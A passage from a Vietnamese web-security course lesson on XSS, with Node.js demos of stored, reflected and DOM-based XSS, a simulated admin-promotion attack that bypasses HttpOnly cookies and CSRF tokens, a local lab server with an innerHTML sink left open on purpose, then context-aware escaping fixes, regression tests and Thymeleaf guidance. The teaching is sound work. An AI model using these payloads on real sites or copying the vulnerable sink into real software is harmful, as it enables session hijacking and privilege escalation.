const serverSide = serverStaticRoomShell(domUrl);
console.log('[SENT TO SERVER] ', serverSide.sentToServer);
console.log('[SERVER HTML]    ', serverSide.html);
console.log('[SERVER CHECK]   ', detectExecutableMarkup(serverSide.html));
const domAfterJs = clientDomScriptUnsafe(domUrl, serverSide.html);
console.log('[DOM AFTER JS]   ', domAfterJs);
console.log('[BROWSER CHECK]  ', detectExecutableMarkup(domAfterJs));

db.close();</code></pre>

<div class="out">=== 1. STORED XSS (saved in SQLite, runs for every viewer) ===
[HTML]    &lt;h1&gt;Room B301&lt;/h1&gt;&lt;ul&gt;&lt;li&gt;&lt;b&gt;cuong:&lt;/b&gt; May chieu phong B301 hoat dong tot.&lt;/li&gt;&lt;li&gt;&lt;b&gt;mallory:&lt;/b&gt; &lt;img src=x onerror="fetch('/api/admin/promote?u=mallory')"&gt;&lt;/li&gt;&lt;/ul&gt;
[RESULT]  [ &#96;&lt;img&gt; event onerror="fetch('/api/admin/promote?u=mallory')"&#96; ]

=== 2. REFLECTED XSS (lives only in the malicious link) ===
[URL]     http://127.0.0.1:18521/search?q=%3Csvg%20onload%3D%22stealSession()%22%3E
[HTML]    &lt;p&gt;No rooms matched: &lt;svg onload="stealSession()"&gt;&lt;/p&gt;
[RESULT]  [ '&lt;svg&gt; event onload="stealSession()"' ]

=== 3. DOM-BASED XSS (server never sees #hash; browser JS creates the bug) ===
[SENT TO SERVER]  /rooms/B301
[SERVER HTML]     &lt;div id="notice-banner"&gt;&lt;/div&gt;
[SERVER CHECK]    []
[DOM AFTER JS]    &lt;div id="notice-banner"&gt;&lt;img src=x onerror="exfilToken()"&gt;&lt;/div&gt;
[BROWSER CHECK]   [ '&lt;img&gt; event onerror="exfilToken()"' ]</div>

<p>Nhìn kỹ mục 3 trong output: <code>[SENT TO SERVER] /rooms/B301</code> và <code>[SERVER CHECK] []</code>. Máy chủ hoàn toàn không làm sai bước dựng HTML nào, thế nhưng <code>[BROWSER CHECK]</code> vẫn bắt được sự kiện <code>onerror</code> sống ngay trong DOM. Đồng thời, hãy để ý rằng cả ba ví dụ trên <strong>không hề dùng một thẻ <code>&lt;script&gt;</code> nào</strong> — chỉ với <code>&lt;img src=x onerror=...&gt;</code> và <code>&lt;svg onload=...&gt;</code> là JavaScript đã chạy mà chẳng cần tới từ khoá <code>script</code>. Thực tế, theo đặc tả HTML5, thẻ <code>&lt;script&gt;</code> chèn qua <code>innerHTML</code> <strong>không được trình duyệt thực thi</strong> — khiến nhiều bạn thử <code>el.innerHTML = "&lt;script&gt;alert(1)&lt;/script&gt;"</code>, thấy không chạy rồi tưởng nhầm là đã an toàn — trong khi event handler của <code>&lt;img&gt;</code> hay <code>&lt;svg&gt;</code> thì <em>vẫn chạy ngay</em>, nên bộ lọc chỉ chặn <code>&lt;script&gt;</code> là hoàn toàn chưa đủ.</p>

<h4>Demo 2: Hậu quả thật — đánh cắp token VÀ Session Riding vượt qua cả <code>HttpOnly</code> + CSRF token</h4>
<p>Đoạn mã dưới đây chứng minh vì sao XSS vẫn ở mức nghiêm trọng ngay cả khi ứng dụng đã bật cookie <code>HttpOnly</code> và có kiểm tra CSRF token. Hãy chú ý Kịch bản B (Scenario B): <code>document.cookie</code> trả về chuỗi rỗng, nhưng Mallory vẫn nâng quyền tài khoản của mình từ <code>student</code> lên <code>admin</code> thành công.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành 02-hau-qua-that-session-riding.mjs rồi chạy: node 02-hau-qua-that-session-riding.mjs</span>
import { DatabaseSync } from 'node:sqlite';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (
    email TEXT PRIMARY KEY,
    role TEXT NOT NULL
  );
  INSERT INTO users (email, role) VALUES
    ('admin@labflow.local', 'admin'),
    ('mallory@labflow.local', 'student');
&#96;);

<span class="tok-comment">// Trạng thái phiên đăng nhập của quản trị viên lưu trên máy chủ</span>
const sessions = new Map([
  ['sid_admin_9f3c2a', { email: 'admin@labflow.local', csrfToken: 'csrf_7b4e1d' }],
]);

<span class="tok-comment">// API quản trị được bảo vệ: đòi CẢ cookie phiên hợp lệ LẪN header X-CSRF-Token khớp</span>
function serverPromoteEndpoint(req) {
  const session = sessions.get(req.cookies.sid);
  if (!session) return { status: 401, body: { error: 'Unauthenticated' } };
  if (req.headers['x-csrf-token'] !== session.csrfToken) {
    return { status: 403, body: { error: 'Invalid CSRF token' } };
  }
  const actor = db.prepare('SELECT role FROM users WHERE email = ?').get(session.email);
  if (actor?.role !== 'admin') return { status: 403, body: { error: 'Admin only' } };

  db.prepare("UPDATE users SET role = 'admin' WHERE email = ?").run(req.body.targetEmail);
  return { status: 200, body: { ok: true, promoted: req.body.targetEmail } };
}

<span class="tok-comment">// Mô phỏng tab trình duyệt đã đăng nhập https://labflow.local bằng tài khoản admin</span>
function createVictimBrowser({ httpOnlyCookie, jwtInLocalStorage }) {
  const cookieJar = {
    sid: { value: 'sid_admin_9f3c2a', httpOnly: httpOnlyCookie },
  };
  const localStorage = jwtInLocalStorage ? { access_token: 'eyJhbGciOiJIUzI1NiJ9.admin.sig' } : {};
  <span class="tok-comment">// CSRF token được nhúng trên trang HTML để JS hợp lệ của frontend đọc và gửi kèm</span>
  const domMetaCsrf = 'csrf_7b4e1d';

  return {
    <span class="tok-comment">// JS chỉ đọc được các cookie có httpOnly === false</span>
    readDocumentCookie() {
      return Object.entries(cookieJar)
        .filter(([, c]) =&gt; !c.httpOnly)
        .map(([k, c]) =&gt; &#96;&#36;{k}=&#36;{c.value}&#96;)
        .join('; ');
    },
    readLocalStorage(key) {
      return localStorage[key] ?? null;
    },
    readDomCsrfMeta() {
      return domMetaCsrf;
    },
    <span class="tok-comment">// Gọi fetch cùng origin sẽ TỰ ĐỘNG đính kèm mọi cookie của origin, KỂ CẢ HttpOnly!</span>
    sameOriginPost(path, headers, body) {
      const attachedCookies = Object.fromEntries(
        Object.entries(cookieJar).map(([k, c]) =&gt; [k, c.value])
      );
      if (path === '/api/admin/promote') {
        return serverPromoteEndpoint({ cookies: attachedCookies, headers, body });
      }
      return { status: 404, body: { error: 'Not found' } };
    },
  };
}

console.log('=== Scenario A: Non-HttpOnly cookie + JWT in localStorage ===');
const browserA = createVictimBrowser({ httpOnlyCookie: false, jwtInLocalStorage: true });
console.log('[XSS reads document.cookie]       ', browserA.readDocumentCookie());
console.log('[XSS reads localStorage token]    ', browserA.readLocalStorage('access_token'));

console.log('&#92;n=== Scenario B: HttpOnly cookie + CSRF token protection enabled ===');
const browserB = createVictimBrowser({ httpOnlyCookie: true, jwtInLocalStorage: false });
console.log('[Users BEFORE XSS]                ', JSON.stringify(db.prepare('SELECT * FROM users ORDER BY email').all()));
console.log('[XSS tries document.cookie]       ', JSON.stringify(browserB.readDocumentCookie()));
console.log('[XSS tries localStorage token]    ', JSON.stringify(browserB.readLocalStorage('access_token')));

<span class="tok-comment">// Dù không đọc được chuỗi cookie, XSS vẫn mượn phiên admin ngay trong trình duyệt!</span>
const stolenCsrf = browserB.readDomCsrfMeta();
console.log('[XSS reads CSRF token from DOM]   ', stolenCsrf);
const res = browserB.sameOriginPost(
  '/api/admin/promote',
  { 'x-csrf-token': stolenCsrf },
  { targetEmail: 'mallory@labflow.local' }
);
console.log('[XSS calls /api/admin/promote]    ', JSON.stringify(res));
console.log('[Users AFTER XSS]                 ', JSON.stringify(db.prepare('SELECT * FROM users ORDER BY email').all()));

db.close();</code></pre>

<div class="out">=== Scenario A: Non-HttpOnly cookie + JWT in localStorage ===
[XSS reads document.cookie]        sid=sid_admin_9f3c2a
[XSS reads localStorage token]     eyJhbGciOiJIUzI1NiJ9.admin.sig

=== Scenario B: HttpOnly cookie + CSRF token protection enabled ===
[Users BEFORE XSS]                 [{"email":"admin@labflow.local","role":"admin"},{"email":"mallory@labflow.local","role":"student"}]
[XSS tries document.cookie]        ""
[XSS tries localStorage token]     null
[XSS reads CSRF token from DOM]    csrf_7b4e1d
[XSS calls /api/admin/promote]     {"status":200,"body":{"ok":true,"promoted":"mallory@labflow.local"}}
[Users AFTER XSS]                  [{"email":"admin@labflow.local","role":"admin"},{"email":"mallory@labflow.local","role":"admin"}]</div>

<p>Đọc kỹ dòng cuối cùng: <code>"email":"mallory@labflow.local","role":"admin"</code> — hoàn thành mà không hề đọc được <code>document.cookie</code> và cũng chẳng có token nào trong <code>localStorage</code>. Đó là lý do các kỹ sư bảo mật luôn coi một lỗ hổng XSS trên trang quản trị tương đương với việc mất toàn quyền quản trị.</p>

<h4>Thử thêm trên trình duyệt thật ở máy bạn (<code>127.0.0.1:18521</code>)</h4>
<p>Nếu muốn tự mắt thấy DevTools của trình duyệt thật chạy Reflected XSS và DOM XSS, bạn lưu máy chủ ngắn dưới đây thành <code>xss-browser-lab.mjs</code>, chạy <code>node xss-browser-lab.mjs</code> trên máy mình, rồi mở <code>http://127.0.0.1:18521/rooms#notice=%3Cimg%20src%3Dx%20onerror%3D%22document.title%3D'DOM-XSS'%22%3E</code> và so sánh cửa sổ <em>View Page Source</em> với tab <em>Elements</em> (bấm <code>Ctrl+C</code> để tắt sau khi xem). <em>(Đoạn này không chạy trong bài; cùng hành vi với Demo 1 nhưng hiển thị trực tiếp trên trình duyệt thật.)</em></p>

<pre><code class="language-javascript"><span class="tok-comment">// Lab trình duyệt cục bộ — CHỈ gắn vào 127.0.0.1, tuyệt đối không gắn 0.0.0.0!</span>
import http from 'node:http';

const server = http.createServer((req, res) =&gt; {
  const url = new URL(req.url, 'http://127.0.0.1:18521');
  const q = url.searchParams.get('q') ?? '';
  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
  res.end(&#96;&lt;!doctype html&gt;&lt;html&gt;&lt;body&gt;
    &lt;h2&gt;Local XSS Lab (127.0.0.1 only)&lt;/h2&gt;
    &lt;p&gt;Reflected query: &#36;{q}&lt;/p&gt;
    &lt;div id="notice"&gt;&lt;/div&gt;
    &lt;script&gt;
      const params = new URLSearchParams(location.hash.slice(1));
      if (params.has('notice')) {
        // SINK CỐ Ý CÓ LỖ HỔNG: innerHTML
        document.getElementById('notice').innerHTML = params.get('notice');
      }
    &lt;/script&gt;
  &lt;/body&gt;&lt;/html&gt;&#96;);
});

server.listen(18521, '127.0.0.1', () =&gt; {
  console.log('Local XSS lab running at http://127.0.0.1:18521 (Ctrl+C to stop)');
});</code></pre>

<h3>Vá cả ba loại XSS: mã hoá theo đúng ngữ cảnh đầu ra và dùng API DOM an toàn</h3>
<p>Ở <a href="/courses/web-security/learn?lessonSlug=sec-1-4-phong-thu">Bài 1.4</a>, ta đã làm quen với nguyên tắc vàng của mã hoá đầu ra: <strong>không bao giờ mã hoá mù quáng một kiểu cho mọi nơi — phải mã hoá theo đúng ngữ cảnh (context) nơi dữ liệu hạ cánh</strong>. Một hàm <code>escapeHtml()</code> duy nhất bảo vệ được phần thân thẻ HTML và thuộc tính có dấu ngoặc kép, nhưng <em>chưa đủ</em> cho đường dẫn <code>href</code> hay khối JSON nằm trong thẻ <code>&lt;script&gt;</code>.</p>

<p>Hãy xem cả năm ngữ cảnh và vá trọn vẹn mọi lỗi ở Demo 1 trong một module chạy thật (ghi chú cú pháp JS: dòng <code>import.meta.url === pathToFileURL(process.argv[1]).href</code> kiểm tra xem tệp có đang được chạy trực tiếp bằng lệnh <code>node</code> hay không — nếu chạy trực tiếp thì in kết quả demo, còn nếu bị Demo 4 <code>import</code> vào để test thì không in rác ra màn hình):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành 03-va-theo-ngu-canh.mjs rồi chạy: node 03-va-theo-ngu-canh.mjs</span>
import { pathToFileURL } from 'node:url';

<span class="tok-comment">// Ngữ cảnh 1 &amp; 2: Thân thẻ HTML và giá trị thuộc tính có bọc ngoặc kép</span>
export function escapeHtml(value) {
  return String(value ?? '')
    .replaceAll('&amp;', '&amp;amp;')
    .replaceAll('&lt;', '&amp;lt;')
    .replaceAll('&gt;', '&amp;gt;')
    .replaceAll('"', '&amp;quot;')
    .replaceAll("'", '&amp;#39;');
}

<span class="tok-comment">// Ngữ cảnh 3: URL đặt vào href / src — chỉ HTML-escape KHÔNG chặn được javascript:</span>
export function safeHref(rawUrl) {
  <span class="tok-comment">// Gỡ ký tự điều khiển ASCII và khoảng trắng hai đầu (chặn kiểu "&#92;tJaVaScRiPt:...")</span>
  const cleaned = String(rawUrl ?? '').replace(/[&#92;u0000-&#92;u001F&#92;u007F]/g, '').trim();
  if (!cleaned) return '#';
  <span class="tok-comment">// Cho phép đường dẫn nội bộ bắt đầu bằng đúng một dấu "/" (chặn "//evil.com" và "/&#92;evil.com" — trình duyệt đổi "&#92;" thành "/")</span>
  if (/^&#92;/(?![&#92;/&#92;&#92;])/.test(cleaned)) {
    return cleaned;
  }
  try {
    const parsed = new URL(cleaned);
    if (parsed.protocol === 'http:' || parsed.protocol === 'https:') {
      return parsed.href;
    }
  } catch {
    <span class="tok-comment">// URL sai cú pháp rơi xuống giá trị dự phòng an toàn</span>
  }
  return '#';
}

<span class="tok-comment">// Ngữ cảnh 4: JSON nhúng trong &lt;script&gt; — JSON.stringify KHÔNG thoát "&lt;/script&gt;"!</span>
export function safeInlineJson(data) {
  return JSON.stringify(data)
    .replaceAll('&lt;', '&#92;&#92;u003c')
    .replaceAll('&gt;', '&#92;&#92;u003e')
    .replaceAll('&amp;', '&#92;&#92;u0026')
    .replaceAll('&#92;u2028', '&#92;&#92;u2028')
    .replaceAll('&#92;u2029', '&#92;&#92;u2029');
}

<span class="tok-comment">// Ngữ cảnh 5: Chèn vào DOM an toàn (mô phỏng trên Node cho bản vá thật trên trình duyệt: el.textContent = params.get('notice'))</span>
export function renderDomNoticeSafe(fullBrowserUrl) {
  const url = new URL(fullBrowserUrl);
  const hashParams = new URLSearchParams(url.hash.replace(/^#/, ''));
  const notice = hashParams.get('notice') ?? '';
  <span class="tok-comment">// Node không có DOM nên hàm trả JSON mô phỏng nút văn bản (trên trình duyệt thật chỉ cần: el.textContent = notice)</span>
  return {
    nodeType: 'TEXT_NODE',
    textContent: notice,
    serializedHtml: &#96;&lt;div id="notice-banner"&gt;&#36;{escapeHtml(notice)}&lt;/div&gt;&#96;,
  };
}

export function renderCommentSafe(author, body) {
  return &#96;&lt;li&gt;&lt;b&gt;&#36;{escapeHtml(author)}:&lt;/b&gt; &#36;{escapeHtml(body)}&lt;/li&gt;&#96;;
}

export function renderSearchInputSafe(query) {
  <span class="tok-comment">// LUÔN bọc giá trị thuộc tính trong ngoặc kép + escapeHtml</span>
  return &#96;&lt;input name="q" value="&#36;{escapeHtml(query)}"&gt;&lt;p&gt;Search: &#36;{escapeHtml(query)}&lt;/p&gt;&#96;;
}

export function renderProfileLinkSafe(label, website) {
  const href = safeHref(website);
  return &#96;&lt;a href="&#36;{escapeHtml(href)}"&gt;&#36;{escapeHtml(label)}&lt;/a&gt;&#96;;
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  console.log('=== 1. Stored XSS payload neutralized in HTML body ===');
  console.log(renderCommentSafe('mallory', '&lt;img src=x onerror="fetch(&#92;'/api/admin/promote&#92;')"&gt;'));
  console.log(renderCommentSafe("O'Brien &amp; Co.", 'Room B301 &lt;OK&gt;'));

  console.log('&#92;n=== 2. Reflected XSS &amp; attribute breakout neutralized ===');
  console.log(renderSearchInputSafe('" autofocus onfocus="alert(1)'));

  console.log('&#92;n=== 3. URL protocol allowlist blocks javascript: and data: ===');
  for (const u of [
    'https://labflow.local/rooms/B301',
    '/rooms/B301',
    'javascript:alert(1)',
    '  &#92;tJaVaScRiPt:alert(document.domain)',
    'data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;',
    '//evil.example/steal',
    '/&#92;&#92;evil.example',
  ]) {
    console.log(&#96;&#36;{JSON.stringify(u)} =&gt; &#36;{renderProfileLinkSafe('Website', u)}&#96;);
  }

  console.log('&#92;n=== 4. Inline JSON safely escapes &lt;/script&gt; breakout ===');
  const payload = { bio: '&lt;/script&gt;&lt;script&gt;alert(1)&lt;/script&gt;' };
  console.log('[UNSAFE JSON.stringify] ', &#96;&lt;script&gt;window.__DATA__=&#36;{JSON.stringify(payload)}&lt;/script&gt;&#96;);
  console.log('[SAFE   safeInlineJson] ', &#96;&lt;script&gt;window.__DATA__=&#36;{safeInlineJson(payload)}&lt;/script&gt;&#96;);

  console.log('&#92;n=== 5. DOM XSS fixed with textContent semantics ===');
  const domUrl = 'http://127.0.0.1:18521/rooms/B301#notice=' + encodeURIComponent('&lt;img src=x onerror="exfil()"&gt;');
  console.log(JSON.stringify(renderDomNoticeSafe(domUrl)));
}</code></pre>

<div class="out">=== 1. Stored XSS payload neutralized in HTML body ===
&lt;li&gt;&lt;b&gt;mallory:&lt;/b&gt; &amp;lt;img src=x onerror=&amp;quot;fetch(&amp;#39;/api/admin/promote&amp;#39;)&amp;quot;&amp;gt;&lt;/li&gt;
&lt;li&gt;&lt;b&gt;O&amp;#39;Brien &amp;amp; Co.:&lt;/b&gt; Room B301 &amp;lt;OK&amp;gt;&lt;/li&gt;

=== 2. Reflected XSS &amp; attribute breakout neutralized ===
&lt;input name="q" value="&amp;quot; autofocus onfocus=&amp;quot;alert(1)"&gt;&lt;p&gt;Search: &amp;quot; autofocus onfocus=&amp;quot;alert(1)&lt;/p&gt;

=== 3. URL protocol allowlist blocks javascript: and data: ===
"https://labflow.local/rooms/B301" =&gt; &lt;a href=&quot;https://labflow.local/rooms/B301&quot;&gt;Website&lt;/a&gt;
"/rooms/B301" =&gt; &lt;a href=&quot;/rooms/B301&quot;&gt;Website&lt;/a&gt;
"javascript:alert(1)" =&gt; &lt;a href="#"&gt;Website&lt;/a&gt;
"  &#92;tJaVaScRiPt:alert(document.domain)" =&gt; &lt;a href="#"&gt;Website&lt;/a&gt;
"data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;" =&gt; &lt;a href="#"&gt;Website&lt;/a&gt;
"//evil.example/steal" =&gt; &lt;a href="#"&gt;Website&lt;/a&gt;
"/&#92;&#92;evil.example" =&gt; &lt;a href="#"&gt;Website&lt;/a&gt;

=== 4. Inline JSON safely escapes &lt;/script&gt; breakout ===
[UNSAFE JSON.stringify]  &lt;script&gt;window.__DATA__={"bio":"&lt;/script&gt;&lt;script&gt;alert(1)&lt;/script&gt;"}&lt;/script&gt;
[SAFE   safeInlineJson]  &lt;script&gt;window.__DATA__={"bio":"&#92;u003c/script&#92;u003e&#92;u003cscript&#92;u003ealert(1)&#92;u003c/script&#92;u003e"}&lt;/script&gt;

=== 5. DOM XSS fixed with textContent semantics ===
{"nodeType":"TEXT_NODE","textContent":"&lt;img src=x onerror=&#92;"exfil()&#92;"&gt;","serializedHtml":"&lt;div id=&#92;"notice-banner&#92;"&gt;&amp;lt;img src=x onerror=&amp;quot;exfil()&amp;quot;&amp;gt;&lt;/div&gt;"}</div>

<p>Hai điểm cần chú ý trong Demo 3: thứ nhất, <code>safeHref</code> chặn cả <code>/&#92;evil.example</code> bên cạnh <code>//evil.example/steal</code> vì trình duyệt coi dấu gạch chéo ngược <code>&#92;</code> như <code>/</code> trong URL <code>http(s)</code>, âm thầm biến <code>/&#92;evil.example</code> thành đường dẫn ra miền ngoài <code>//evil.example</code> (open redirect / link lừa đảo). Thứ hai, Ngữ cảnh 5 trả về JSON chỉ vì Node.js không có DOM trình duyệt — trong mã frontend thật, bản vá DOM XSS đơn giản là đổi <code>el.innerHTML = params.get('notice')</code> thành <code>el.textContent = params.get('notice')</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Ba chỗ tinh vi mà chỉ gọi <code>escapeHtml()</code> VẪN để lọt XSS.</strong> (1) <strong>Thuộc tính không có dấu ngoặc:</strong> nếu bạn viết <code>&lt;input value=&#36;{escapeHtml(q)}&gt;</code> mà bỏ ngoặc kép, payload <code>x autofocus onfocus=alert(1)</code> không chứa bất kỳ dấu <code>&lt;</code>, <code>&gt;</code> hay <code>"</code> nào — nó thoát ra khỏi thuộc tính <code>value</code> chỉ bằng một dấu cách! Luôn bọc thuộc tính trong dấu ngoặc kép. (2) <strong>Đường dẫn <code>href</code> / <code>src</code>:</strong> <code>javascript:alert(1)</code> không có ký tự đặc biệt HTML nào nên <code>escapeHtml()</code> để nguyên; bắt buộc phải kiểm danh sách trắng giao thức <code>http:</code> / <code>https:</code> (hoặc đường dẫn tương đối bắt đầu bằng đúng một dấu <code>/</code>, chặn <code>//</code> và <code>/&#92;</code>). (3) <strong>JSON nhúng trong thẻ <code>&lt;script&gt;</code>:</strong> bộ phân tích HTML của trình duyệt quét tìm đúng chuỗi chữ <code>&lt;/script&gt;</code> <em>trước cả khi</em> trình duyệt chạy JavaScript, nên <code>JSON.stringify()</code> trần cho phép chuỗi <code>&lt;/script&gt;&lt;script&gt;...</code> cắt ngang khối JSON để mở thẻ script mới.</p></div>

<p>Trong dự án thật, bạn rất ít khi phải tự ghép chuỗi HTML bằng tay: React và Next.js tự thoát biểu thức JSX theo mặc định (xem <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Bài 2.2</a> để biết cơ chế tự escape của React và các cửa thoát như <code>dangerouslySetInnerHTML</code> hay <code>href="javascript:..."</code>), còn khi tính năng thật sự cần cho người dùng nhập HTML định dạng hoặc Markdown thì phải đi qua bộ làm sạch dựa trên cây AST như DOMPurify (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>) kết hợp lớp lưới bảo vệ Content Security Policy (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>).</p>

<h4>Demo 4: Khoá bản vá bằng bộ test hồi quy tự động với <code>node --test</code></h4>
<p>Mọi bản vá XSS cần đi kèm bài test hồi quy tự động để một lần chỉnh sửa vội về sau không làm mở lại lỗ hổng:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành 04-test-hoi-quy-xss.mjs rồi chạy: node --test 04-test-hoi-quy-xss.mjs</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import {
  escapeHtml,
  safeHref,
  safeInlineJson,
  renderCommentSafe,
  renderSearchInputSafe,
  renderDomNoticeSafe,
} from './03-va-theo-ngu-canh.mjs';

test('escapes stored XSS payloads in comment HTML body', () =&gt; {
  const html = renderCommentSafe('mallory', '&lt;img src=x onerror="alert(1)"&gt;');
  assert.ok(!html.includes('&lt;img'));
  assert.ok(html.includes('&amp;lt;img src=x onerror=&amp;quot;alert(1)&amp;quot;&amp;gt;'));
});

test('escapes reflected XSS and double-quote attribute breakouts', () =&gt; {
  const html = renderSearchInputSafe('" onfocus="alert(1)&gt;&lt;script&gt;x&lt;/script&gt;');
  assert.ok(!html.includes('&lt;script&gt;'));
  assert.ok(html.includes('value="&amp;quot; onfocus=&amp;quot;alert(1)&amp;gt;&amp;lt;script&amp;gt;x&amp;lt;/script&amp;gt;"'));
});

test('blocks javascript:, mixed-case, and data: URLs while allowing safe links', () =&gt; {
  assert.equal(safeHref('javascript:alert(1)'), '#');
  assert.equal(safeHref(' &#92;tJaVaScRiPt:alert(1)'), '#');
  assert.equal(safeHref('data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;'), '#');
  assert.equal(safeHref('https://labflow.local/rooms/B301'), 'https://labflow.local/rooms/B301');
  assert.equal(safeHref('/rooms/B301'), '/rooms/B301');
});

test('neutralizes &lt;/script&gt; breakout inside inline JSON script block', () =&gt; {
  const encoded = safeInlineJson({ name: '&lt;/script&gt;&lt;script&gt;alert(1)&lt;/script&gt;' });
  assert.ok(!encoded.includes('&lt;/script&gt;'));
  assert.ok(encoded.includes('&#92;&#92;u003c/script&#92;&#92;u003e'));
  <span class="tok-comment">// Vẫn là JSON hợp lệ hoàn toàn khi JSON.parse đọc lại</span>
  assert.equal(JSON.parse(encoded).name, '&lt;/script&gt;&lt;script&gt;alert(1)&lt;/script&gt;');
});

test('renders DOM hash notice as pure text node without executable HTML', () =&gt; {
  const url = 'http://127.0.0.1:18521/rooms/B301#notice=' + encodeURIComponent('&lt;svg onload=alert(1)&gt;');
  const rendered = renderDomNoticeSafe(url);
  assert.equal(rendered.nodeType, 'TEXT_NODE');
  assert.ok(!rendered.serializedHtml.includes('&lt;svg'));
  assert.equal(escapeHtml("O'Brien"), 'O&amp;#39;Brien');
});</code></pre>

<div class="out">✔ escapes stored XSS payloads in comment HTML body (0.454416ms)
✔ escapes reflected XSS and double-quote attribute breakouts (0.078625ms)
✔ blocks javascript:, mixed-case, and data: URLs while allowing safe links (0.510875ms)
✔ neutralizes &lt;/script&gt; breakout inside inline JSON script block (0.118459ms)
✔ renders DOM hash notice as pure text node without executable HTML (0.132125ms)
ℹ tests 5
ℹ suites 0
ℹ pass 5
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 61.547083</div>

<h3>Bên Spring Boot / Java: Thymeleaf <code>th:text</code> vs <code>th:utext</code> và OWASP Java Encoder</h3>
<p>Khi đi thực tập OJT hoặc làm dự án doanh nghiệp bằng Spring Boot, nguyên tắc tách ngữ cảnh đầu ra vẫn y hệt. Giải thích nhanh vài annotation (chú thích) Java dùng trong đoạn mã dưới: <code>@Controller</code> đánh dấu lớp trả về tên tệp giao diện HTML (như <code>"rooms-search"</code> do Thymeleaf dựng), <code>@GetMapping</code> ánh xạ đường dẫn HTTP GET, <code>@RequestParam</code> đọc tham số trên URL, còn <code>Model</code> dùng để truyền biến sang giao diện. <em>(Đoạn này không chạy trong bài; cùng hành vi mã hoá theo ngữ cảnh với Demo 3 ở trên.)</em></p>

<pre><code class="language-java"><span class="tok-comment">// Controller Spring Boot (minh hoạ — cùng nguyên tắc ngữ cảnh với Demo 3)</span>
import java.net.URI;
import org.owasp.encoder.Encode;
import org.springframework.stereotype.Controller;
import org.springframework.ui.Model;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestParam;

@Controller
public class RoomViewController {

  @GetMapping("/rooms/search")
  public String searchRooms(@RequestParam(defaultValue = "") String q,
                            @RequestParam(defaultValue = "") String website,
                            Model model) {
    model.addAttribute("query", q);
    <span class="tok-comment">// Lọc danh sách trắng giao thức URL ở server trước khi đưa vào th:href</span>
    model.addAttribute("safeWebsite", allowHttpOrRelative(website));
    return "rooms-search"; <span class="tok-comment">// dựng templates/rooms-search.html bằng Thymeleaf</span>
  }

  private String allowHttpOrRelative(String raw) {
    String cleaned = raw == null ? "" : raw.replaceAll("[&#92;&#92;u0000-&#92;&#92;u001F&#92;&#92;u007F]", "").trim();
    if (cleaned.startsWith("/") &amp;&amp; !cleaned.startsWith("//") &amp;&amp; !cleaned.startsWith("/&#92;&#92;")) return cleaned;
    try {
      String scheme = URI.create(cleaned).getScheme();
      if ("http".equalsIgnoreCase(scheme) || "https".equalsIgnoreCase(scheme)) return cleaned;
    } catch (IllegalArgumentException ignored) {}
    return "#";
  }

  <span class="tok-comment">// Nếu BẮT BUỘC phải tự ghép đoạn HTML trong code Java, dùng OWASP Java Encoder:</span>
  public String buildManualBadge(String label) {
    return "&lt;span title=&#92;"" + Encode.forHtmlAttribute(label) + "&#92;"&gt;"
        + Encode.forHtml(label) + "&lt;/span&gt;";
  }
}

<span class="tok-comment">/* Bên trong templates/rooms-search.html (Thymeleaf):
 * AN TOÀN:   &lt;p th:text="&#36;{query}"&gt;&lt;/p&gt;               (tự HTML-escape mặc định)
 * AN TOÀN:   &lt;a th:href="&#36;{safeWebsite}"&gt;Website&lt;/a&gt; (đã kiểm giao thức)
 * NGUY HIỂM: &lt;p th:utext="&#36;{query}"&gt;&lt;/p&gt;              (in HTML thô không escape -&gt; XSS!)
 * NGUY HIỂM: trả chuỗi "&lt;p&gt;" + q + "&lt;/p&gt;" từ @RestController với text/html
 */</span></code></pre>

<p>Trong Thymeleaf, <code>th:text</code> tự thoát HTML an toàn, còn <code>th:utext</code> (viết tắt của <em>unescaped text</em> — văn bản không thoát ký tự) in thẳng HTML thô — hãy coi mọi chỗ dùng <code>th:utext</code> nguy hiểm ngang với <code>innerHTML</code> bên JavaScript. Với các dự án JSP cũ (hay gặp ở môn Java Web ở trường), tránh in trần <code>&#36;{param.q}</code> mà phải bọc bằng JSTL <code>&lt;c:out value="&#36;{param.q}" /&gt;</code> hoặc <code>Encode.forHtml(...)</code>.</p>

<h3>Góc kẻ xấu: cách dò XSS, sự cố thật và bài học từ dự án sinh viên</h3>

<h4>Cách kẻ xấu và chuyên gia kiểm thử phát hiện XSS</h4>
<ul>
  <li><strong>Bước 1 — Thả chuỗi dò vô hại (Canary string):</strong> trong lab của mình, nhập một chuỗi đặc trưng như <code>xssprobe7391"'&lt;&gt;</code> vào ô nhập liệu hoặc tham số URL, rồi tìm chuỗi <code>xssprobe7391</code> trong cả <em>View Page Source</em> lẫn tab <em>Elements</em> của DevTools. Quan sát xem chuỗi rơi vào ngữ cảnh nào (thân thẻ, trong thuộc tính có ngoặc, thuộc tính không ngoặc, <code>href</code>, hay bên trong <code>&lt;script&gt;</code>) và những ký tự nào không bị thoát.</li>
  <li><strong>Bước 2 — Lần luồng Source → Sink cho DOM XSS:</strong> tìm trong mã frontend các từ khoá <code>innerHTML</code>, <code>outerHTML</code>, <code>insertAdjacentHTML</code>, <code>document.write</code>, <code>dangerouslySetInnerHTML</code> rồi kiểm ngược xem chúng có nhận dữ liệu từ <code>location.hash</code>, <code>location.search</code>, <code>document.referrer</code> hay <code>postMessage</code> không.</li>
